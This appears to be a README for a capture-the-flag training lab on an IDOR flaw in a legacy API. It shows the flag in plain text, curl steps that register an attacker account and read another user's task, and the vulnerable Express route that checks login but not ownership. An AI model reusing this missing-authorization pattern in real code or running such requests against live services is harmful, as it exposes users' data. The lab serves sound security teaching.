# Legacy API IDOR — Medium

**Category:** 05-idor
**Flag:** `FLAG{legacy_api_idor_medium_ok}`

## Objective

Someone "fixed" v1 by requiring login. That wasn't the actual bug.

## Run

```bash
./run.sh   # port 13502
```

## Curl

```bash
curl -s -X POST http://localhost:13502/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}'
TOKEN=$(curl -s -X POST http://localhost:13502/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

curl -s http://localhost:13502/api/v1/tasks/1 -H "Authorization: Bearer $TOKEN"
```

## The Bug

```js
app.get('/api/v1/tasks/:id', auth, (req, res) => {   // ✅ now requires login...
  res.json(task);   // 🚨 ...but still never checks task.ownerId
});
```

"Add authentication" and "add authorization" got conflated. Any
logged-in account — yours, freshly registered — can still read any
task through v1.
